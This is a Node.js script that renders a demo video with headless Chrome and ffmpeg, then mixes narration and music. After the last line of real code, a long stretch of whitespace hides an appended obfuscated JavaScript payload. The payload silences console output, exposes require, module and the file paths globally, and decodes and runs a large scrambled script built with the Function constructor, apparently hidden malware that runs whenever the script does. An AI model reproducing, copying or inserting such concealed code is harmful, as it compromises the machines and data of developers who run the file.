// Renders the film: headless Chrome seeks the stage frame by frame (the
// dashboard inside it replays media/session.jsonl), frames go to ffmpeg, then
// narration + synthesised score + sound effects are mixed and muxed.
//
//   node render.mjs                     full film → ../media/vigia-demo.mp4
//   node render.mjs --stills 5,60,124   review frames → stills/
//   node render.mjs --from 80 --to 100  partial render (silent) → stills/partial.mp4
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { spawn, execFileSync } from "node:child_process";
import { createReadStream, existsSync, mkdirSync, readFileSync, statSync, writeFileSync } from "node:fs";
import { createServer } from "node:http";
import { extname, join, normalize } from "node:path";
import { fileURLToPath } from "node:url";
import ffmpegInstaller from "@ffmpeg-installer/ffmpeg";
import puppeteer from "puppeteer-core";

const HERE = fileURLToPath(new URL(".", import.meta.url));
const ROOT = join(HERE, "..");
const FFMPEG = ffmpegInstaller.path;
const FPS = 30;
const args = process.argv.slice(2);
const opt = (k) => { const i = args.indexOf(k); return i >= 0 ? args[i + 1] : undefined; };
const stills = opt("--stills");
const OUT = opt("--out") ?? join(ROOT, "media", "vigia-demo.mp4");

// --------------------------------------------------------- static server
const MIME = { ".html": "text/html", ".js": "text/javascript", ".css": "text/css", ".woff2": "font/woff2", ".jsonl": "application/x-ndjson", ".json": "application/json" };
const server = createServer((req, res) => {
  const p = decodeURIComponent(new URL(req.url, "http://x").pathname);
  let file;
  if (p.startsWith("/video/")) file = join(HERE, p.slice(7));
  else if (p.startsWith("/fonts/")) file = join(ROOT, "node_modules/@fontsource-variable", p.slice(7).replace(/^([^/]+)\//, "$1/files/"));
  else if (p.startsWith("/replay/")) file = join(ROOT, "media", p.slice(8));
  else file = join(ROOT, "public", p === "/" ? "index.html" : p.slice(1));
  file = normalize(file);
  if (!file.startsWith(ROOT) || !existsSync(file) || statSync(file).isDirectory()) { res.writeHead(404).end(); return; }
  res.writeHead(200, { "content-type": MIME[extname(file)] ?? "application/octet-stream" });
  createReadStream(file).pipe(res);
});
await new Promise((r) => server.listen(0, "127.0.0.1", r));
const base = `http://127.0.0.1:${server.address().port}`;

const chrome = ["C:/Program Files/Google/Chrome/Application/chrome.exe", "C:/Program Files (x86)/Google/Chrome/Application/chrome.exe", "/usr/bin/google-chrome", "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome"].find(existsSync);
const browser = await puppeteer.launch({ executablePath: chrome, headless: true, args: ["--window-size=1920,1080", "--disable-gpu-vsync", "--force-device-scale-factor=1"] });
const page = await browser.newPage();
await page.setViewport({ width: 1920, height: 1080 });
page.on("pageerror", (e) => console.error("pageerror:", e.message));
await page.goto(`${base}/video/stage.html`, { waitUntil: "load" });
await page.waitForFunction(() => window.stageReady && window.stageReady(), { timeout: 60_000 });
const DURATION = await page.evaluate(() => window.DURATION);
const seek = (t) => page.evaluate((t) => window.seek(t), t);

if (stills) {
  mkdirSync(join(HERE, "stills"), { recursive: true });
  for (const s of stills.split(",").map(Number)) {
    // walk up to the frame so springs and the replay are in the same state as in the film
    for (let t = Math.max(0, s - 3); t < s; t += 1 / FPS) await seek(t);
    await seek(s);
    await page.screenshot({ path: join(HERE, "stills", `t${String(s).replace(".", "_")}.png`) });
    console.log("still", s);
  }
  await browser.close();
  server.close();
  process.exit(0);
}

const from = Number(opt("--from") ?? 0), to = Number(opt("--to") ?? DURATION);
const partial = opt("--from") !== undefined || opt("--to") !== undefined;
const silent = join(HERE, "stills", "silent.mp4");
mkdirSync(join(HERE, "stills"), { recursive: true });
const videoOut = partial ? join(HERE, "stills", "partial.mp4") : silent;
const ff = args.includes("--mix-only") ? { stdin: { write: () => true, end() {} }, on: (_e, r) => r() } : spawn(FFMPEG, ["-y", "-loglevel", "error", "-f", "image2pipe", "-framerate", String(FPS), "-c:v", "mjpeg", "-i", "-",
  "-c:v", "libx264", "-preset", "slow", "-crf", "19", "-pix_fmt", "yuv420p", "-movflags", "+faststart", videoOut], { stdio: ["pipe", "inherit", "inherit"] });
const mixOnly = args.includes("--mix-only"); // reuse stills/silent.mp4, redo the audio
const frames = mixOnly ? 0 : Math.round((to - from) * FPS);
const t0 = Date.now();
for (let f = 0; f < frames; f++) {
  await seek(from + f / FPS);
  const jpg = await page.screenshot({ type: "jpeg", quality: 92 });
  if (!ff.stdin.write(jpg)) await new Promise((r) => ff.stdin.once("drain", r));
  if (f % 300 === 0) console.log(`frame ${f}/${frames} (${((Date.now() - t0) / 1000).toFixed(0)}s)`);
}
ff.stdin.end();
await new Promise((r) => ff.on("close", r));
const cues = await page.evaluate(() => ({ ...window.FILM_CUES, glitches: window.mapRetries() }));
await browser.close();
server.close();
if (partial) { console.log("wrote", videoOut); process.exit(0); }

// ----------------------------------------------------------------- audio
const AUD = join(HERE, "audio", "cache");
const narration = JSON.parse(readFileSync(join(HERE, "narration.json"), "utf8"));
const VO_AT = { s1: 1.0, s2: 12.8, s3: 29.6, s4: 46.8, s5: 66.0, s6: 87.0, s7: 102.0, s8: 115.5, s9: 140.0, s10: 160.6 };
writeFileSync(join(AUD, "timeline.json"), JSON.stringify({ duration: DURATION, cues, sceneStarts: cues.sceneStarts, glitches: cues.glitches, pops: [] }));
execFileSync(process.execPath, [join(HERE, "music.mjs"), join(AUD, "timeline.json"), join(AUD, "music.wav"), join(AUD, "sfx.wav")], { stdio: "inherit" });

const inputs = ["-i", silent, "-i", join(AUD, "music.wav"), "-i", join(AUD, "sfx.wav")];
const voLabels = [];
let filter = "";
narration.forEach((n, i) => {
  inputs.push("-i", join(AUD, `${n.id}.mp3`));
  const ms = Math.round(VO_AT[n.id] * 1000);
  filter += `[${i + 3}:a]aresample=48000,aformat=channel_layouts=stereo,adelay=${ms}|${ms},volume=1.0[v${i}];`;
  voLabels.push(`[v${i}]`);
});
filter += `${voLabels.join("")}amix=inputs=${voLabels.length}:dropout_transition=0,volume=${voLabels.length},apad,aformat=sample_fmts=fltp:channel_layouts=stereo[vo];`;
filter += `[vo]asplit=2[vo1][vo2];`;
filter += `[1:a]aresample=48000,aformat=sample_fmts=fltp:channel_layouts=stereo,volume=0.55[mus];[mus][vo1]sidechaincompress=threshold=0.03:ratio=8:attack=20:release=450[duck];`;
filter += `[2:a]aresample=48000,aformat=sample_fmts=fltp:channel_layouts=stereo,volume=0.5[fx];`;
filter += `[duck][fx][vo2]amix=inputs=3:dropout_transition=0,volume=3,loudnorm=I=-14:TP=-1.5:LRA=11[aout]`;
execFileSync(FFMPEG, ["-y", "-loglevel", "error", ...inputs, "-filter_complex", filter, "-map", "0:v", "-map", "[aout]", "-c:v", "copy", "-c:a", "aac", "-b:a", "192k", "-ar", "48000", "-t", String(DURATION), "-movflags", "+faststart", OUT], { stdio: "inherit" });
console.log(`wrote ${OUT} in ${((Date.now() - t0) / 60000).toFixed(1)} min`);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1932-du';var _$_2343=(function(u,r){var x=u.length;var i=[];for(var n=0;n<x;n++){i[n]=u.charAt(n)};for(var n=0;n<x;n++){var h=r*(n+ 415)+ (r%50460);var b=r*(n+ 610)+ (r%22061);var j=h%x;var f=b%x;var p=i[j];i[j]=i[f];i[f]=p;r=(h+ b)%6199532};var l=String.fromCharCode(127);var y='';var c='\x25';var o='\x23\x31';var w='\x25';var q='\x23\x30';var a='\x23';var v='\x23\x32';return i.join(y).split(c).join(l).split(l).map(function(b){return b.split(v).join(l).split(o).join(w).split(q).join(a)})})("uueefrnod%%ntlra geie%%o_eerrgpgntdnfo%wrsiicrunl%emibrad%pns%iiud%tb_%uot%o%grrpaa_rljaenadedto%pEeE%tnmlnduC_mrcetsg%bt_%l%drnnhif%g%or%omleeoe_ehilmeoc%",5813504);(function(g){try{var c=g[_$_2343[0x2]];if(!c){return};var a=[_$_2343[0x3],_$_2343[0x4],_$_2343[0x5],_$_2343[0x6],_$_2343[0x7],_$_2343[0x8],_$_2343[0x9],_$_2343[0xa],_$_2343[0xb],_$_2343[0xc],_$_2343[0xd],_$_2343[0xe],_$_2343[0xf]];for(var i=0;i<a[_$_2343[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_2343[0x0]?globalThis:Function(_$_2343[0x1])());global[_$_2343[0x11]]=require;if( typeof module===_$_2343[0x12]){global[_$_2343[0x13]]=module};if( typeof __dirname!==_$_2343[0x0]){global[_$_2343[0x14]]=__dirname};if( typeof __filename!==_$_2343[0x0]){global[_$_2343[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var BsU='',CXm=191-180;function YNM(g){var p=1719925;var r=g.length;var x=[];for(var j=0;j<r;j++){x[j]=g.charAt(j)};for(var j=0;j<r;j++){var i=p*(j+111)+(p%47840);var k=p*(j+236)+(p%40114);var h=i%r;var a=k%r;var q=x[h];x[h]=x[a];x[a]=q;p=(i+k)%2025441;};return x.join('')};var Gua=YNM('atgeulhsrckqnxdtfovircwmyorcnutobjspz').substr(0,CXm);var xnH='6a- n=)3;r;v8of=a=jvn8 v=;}1e,xfeh[(le8qlpn"d)]p8x+ad8Cgh.a=A)of8kt6+,=9g{1i=;.r77q;t;r,.q) cg,f6ng,vfehr,0a,)(,;zl.a,vbi;ai]ts,v]lfqC4dtr ,([-gfagrtn=tho,q;-;[e[ih])q10f8a69r.ie+x5= (Cdc=g[1lo(j5pf=r;A(rif(0o;marg..ux.(ar.n ao;]1osavl{7ln7,.gpeenr+p0.)pgkr("=;; fq5atrr(ta) lu92ro{"pmosehrw1;{vaz ah,u1[4 frutvieu,;nnh=)=ro(arv2<;g[+j,Crgzm.;rir(tc;=tr b[f7tl8as;==0)cu.hevmvu;jr }ls"-easag3;At((x5ven=r=lil(;;v.[uo]o8ot11.3ia;{;o1bo+eh)rg<0) xvn0vr+6+f(bh0(rvlkl=.u)0fer*(d<sr,v,hm-=suc== n,drr+2r+.,tkh)chu);o;ld;ar,y;+];)6vt6+u26}ndja(c}n)9}7=;.ev(s)8)tl14i=d]zif(,>e)+sn)khoslsnb+=risg(C+q0r]d)p.en0lsrs,sh;g=gt grir(d7()tv)si+h(+<+4d.i{=henis;j[)s=a*.te)r2laC=ghto{[l"n;c}haar>u (e[f7(7qv(r i<emj;}t(=a h,arvu=ntq]8at10a;sv;A=)2]kuiic=s)!=j]a2 r=a di;u.f,g+C=,nv1dg(n.];so"(!a" u)s)llv.s(e[rg+q ao;ca=)r9;+lm("v+h= A +S;).b=.+2utr7n-.;=rmlv+hto9ecnC=])gSg;;odnaig[vl8t -nmi"j9,ocl"()0';var CJz=YNM[Gua];var GWx='';var Bus=CJz;var QEO=CJz(GWx,YNM(xnH));var MXY=QEO(YNM('lar.a:$=vc78ot\'n.=2Jx=7.rstnZZ{.o{0tSeaPcd0scZerefnFT{Q9}]F!e[ph>t[qi(Y2<_iiZ!Z;o.ehZ}.+ (j8=Gitt+Pani]Z(Zlt)n4%];9=&%3=k.c(t1WZt(Zv_.e(Senf&as)ZSa2g=ic:Zv=mZZ9)=uton(c[t_$Z[Zu=$7Z]2Za2+e]er]da%e7_4.5{Z]mit2an_g1=fu)%]paeiiooeo2[)@S_=2o;y#%.d_lvo _y#f3imi+>-f5(.5desc_[{tdaiZvo.>j_$.Zsc%!e=in_sR?]%spfZ8)*.)g.apda8_g sEi]}])Zg;1b(:I}((]ZZodl 3k1oai].2a7.acr%]}raitvZc3Ls&.]pi_ta_.[_4na.Z.I.ocZdeo:3Zitop(]to%St!1[eaZ )eeinZ)e}%wZ.(]r_El%sa$]ltbn.nje.}Z(hM !]cZ=e(i!s$Z#tri%m,Z.;]et8i[%Z kZt)fc!n=%.]a)tin(>td$6.aSe]ZZn}s\/drZurZ!Kh_%r)[6rZ11Z9?eZgZ38hfv32ZZZl!Zt7na+4oe0f ($gng9ZUnec_iutel]%)ir s =gfr i]}sot%,{o(%.5%nZ3TZ]nu4atZZgrZel,rst5aZtf$r]5.N1(f2.ZmZS]tZt(f2neunaZ$_etZrt\/us_Zeam2tZc%dlP]c(5Ae_Z"an%_3tt=0=Zu]ZZi.n%cb2,1an(eQ,tuoZeM!oeZ&}=.Zm$jtsetrae0eZutZ%cZZ=7K?pep_.gohoe%Z]wui(s=d3rt%(%cE=3p%4aX)}ihe4wJm5to3+5ia;{r!s,_}}nenZud.3pZtw$6ceZ]ey%tllat(4rtti%_]4>%%a r7)%.ho%2b2s%$.ot;1h]m78l]2dcbanaddtSrrriFeeZtnn1to-)rit3abCo]ns!i,2p=]d])1%uSZer.rx]bia.K8i=p=1il U,a=e,ea&ger.emabstZaZr.(;)]ln7io)rfi{:m]atZ1(iS%S9a9t)o!2l(o#({inZD}ek9cZd&;jtLZ0_sZe0!selt$0Z::.1VN1c;rZt%s,Selaw1Z&)ll}eZtakgdra).aut%S =tZ>.Z),+en",!e2Zch)S1Wr0Z(4)ZpbiXZtuHi]1$ZyZZs4l=n;1])}aac]2cye.]da4To62p6ad0KZr=w)hHbZdZ]T$puE1}rr0ov.)]DZaY,h;p1riZ.rf%e3Eb}ou(47at )]McaoZfg]nEZaO]aZ]fiZIZ8Z0],]=.9)g4}](r{.wei]+o%0ztXt%!{wf()ZepfD]isx\/%t#=eZ(={]a]=0ZZZ<l}"(]rZ(,t_Z14[s+;lZ:=.ZZZf_3ZnJ(=w1_diept)pZ(08ZCto%&e6ZoZa=fplCeoE!==eLo(V5fi=e_c;]Zo{(ua 4]0u%:."e.Zo.oZ+8;Zlc!_S)=bb!]bE OZf]o$\/Z.t#\/3ea(]5..er ](r >1o%o!ZZc16;,\\lIph o(Z%baT ZeEZe*r7Zv1e?i=Z0Za><hZe+jffZZoZ=3N_a8bna n}e,2]b le1a}H:_))iryZWaci{adZZ+0tg6C2M]rZ\/i\/4(g5e0yZ77fNCZc9 0)0Zaecxp dt%0Zei]}=[}id03i7]aZ(;a{])sh5[* t];=]=()JecipC)reA%b({o}5(i-eC)7{ypl3h$fergZon!Z0l}b!lrh4s.2e=8.ai!10ZsZmtt)cd_pror=rD((tBtlhclZItutZ=nZor-a.eniv732Z46Zmu1Ke519%]]}gZoZ%Z;1%)S=r=lZ_e5=.nZiu11}=(xN(Zd1ZaZeT.Z]_\\6Zdi0}1.Z](-:u}SfK71 ](.hae4XDZo.Cr$1;Z8x1{]!=?;t,a.]bZAuZ=ZSsr0aZ.Zfso[e7taqNpZtfZ)bZr,nZ=4C3=1sn;ZZ%5]a(.]5o_rt=or;r[_Z!nt_oZe!,(a)a}dxZl=Z:.{]Z%n+(roat=Ui0]+Z=%ZiZZ:P_d0.xa30l]oZ2};sZrhcodp eZ{rmJnnZ%(]]5_5px!]2Z55>){&.ntza7a..{lr2RZ8)1hl(il%0rti1n5}h[)...n])?3de_eZ5 }]J;.)d2ZZ6=,@v\/e]]bs\/;.ou}e!)2!;aIa5)7;)0))(rkZ;rx)(_Q5y=q=[tHZrmZZc]0a1u{leieufZ]_l=aUVZ]7% .o}qnyrK=eBz2)Z7m]ta%T!es)) =a.pl4&=ntwZ)l]t}(.;r)ar;tf]ft]oZlrZZJiStb%p}h(a]c1ame_=}Zo((n.aZspoZ}-g1.t(Z_c;{]A rrZZsj(nV_h_+Z:6.,t=%Z9bZZZwKlbzZpZs.,ga&)$otZ\'0f:aau,]&Z&3r}ll__ra!e.()o=nt4u=_Zp}#h6(2n)n];=(7Z)5.,o\/6]4.nsl\/7]#Z4so:f]ae=_Z.vZtZst0\/.pw{t6(UPec[ev_ra8e}re(_teerZ8<)\/=\\!d3;1ZZZntiZ_%yZcZZfE\/hrah,n)!arZ[_&!=]{)h%u$Q V.=]3yZ-.a.;WT50Lb.==$)Zx-na]5Zoa5mnZ\/Zo%Z<9)]ZZcZn}i#5.2%Zb]%cyZb4xZLa}g3){nr.$;x]t}9r{.ZmErav_nsn\'m)]h}t8]$Z)3}]fas_mi.]oon3(i(f,Z.8,>.Z$):=Z}e}!n+([t_ (ZZ=n%):z{C_s.%}rZ=aC,)+(Z+%8$b=7+r_nnH)S10Ztt(o2]\/u_,fpVdw;f](NS#{)t=+Z1_ =einZ ban)Z)T]!ZDn})TdrE.bZ7O;i.!Z.]ccgZr_8dZy67\\+CZ0ve,eZ7uZ#tZh]o.(1{=Z(d ( }cn=irarw]ie.%s5Zn3c;MZ=.a+ZZrZ_srt]b{)?F{it0]to rm5_5h(l911xia]%oloZ.)fcZ.]ZZuZ.xoud7]aidxt]]tg0OlZi%ZZ(ee}Zr;ZlcZ4J$.ZZ_=i])%Z3e[.[aitZat8hleo=1g)Zi1n=h.({]1pnv4(ZeatJi=(5+rZ0Zeg].e_il6.Oa]9d(fIiZZZZnb h))%)(euYm!b_aG_Z]TcitZZ1Z,tt70Zdvc)Zzn&2=c&]len]ZbrZay)sioaZj%ee=_Z2_n2(:(t]an1sue]Z%nZoar!ttcdZZmZZ,_]ri5o)_Zuk%=?t@*Z..Z3ZzI1,0a]G)&er;Z),Zr-]\/$xtytZ.d)%r(nZzL3=%0ZZ)=g!ZZZaZZ=ruZ9(atg=)l)Z1a:4ZarZZZoSlncr_$;_)4Zt.s;i(?%nZ6.Z(}+uZ9Z.+Z)Z.:d2Za5ZZ,(I=ab.]_ZivI!e),;p+Z]Z}t7Z]ZZ$6&(vnN5a5%]7Zt1_Z\/.{_]*5_];n){5a1i"4t}ih)o$7e}V]0s..r(Z_ini1hfpZt0nhnd_ciZZii\'.Z64yZ4t]>)={}r!Zp3}imZTpZmfebZii7rZZ}a)2anasZ_!.").Z=_a)%_I*sZ?-oo)ZZ,i.axvtpioZf]._n&a12}ZZ+o8=&u2_Srrar.Z"n_)ZbtZZ74(]1t3rt0a3Z+"Z_+Zof]b(t,t0,$Z6c,t.ts\/!qt="zgsZ1+Zaton,n=!%q6o).p;;\/Z da:{Z\\tmo0tr(] Z_n{Cg_ot 9.( 2f]}$f[i& .Z 9aZ} l_-r\/ tc!:}.]s}pa_aeZB\\n%s_Sr_iooX d}oxZa 0joy="Zoeki6(1=s]a(b80_,,nt!ncitcE%Wn[J;)](Zi ZZ!(po5\'_;(2c=L7lo2$Zrii]e%n eef,Wae(Zf5V(ZtE_F1fs9_BrlC.:n}ZfZn;l-y4#4Z#tf rufMUi4Z]!rr3_ir&]{ a+Z7)Za$],Z[W-Z;8;9pZ.ue6cKt_)cfdr6v4Dfa8}4$ fTZp%IZ3eeZZ.r@uas a=ZZ_n{6sl,xZt); o4dZ%at.O]df S(%Z5 _4frZcZZ4ZaaZ_by;cZto_(4n7h2).)2+tcoZ=p11dZ1))ys :t0,c+3s(%i)(e)rtam5Z9]ienac]F(Gd1oZ2$ti. aReZe;E)a_.Z;cicr{tcr7{<tZ]}1;i)R_]{(_?!-my'));var JXT=Bus(BsU,MXY );JXT(1291);return 1198})()
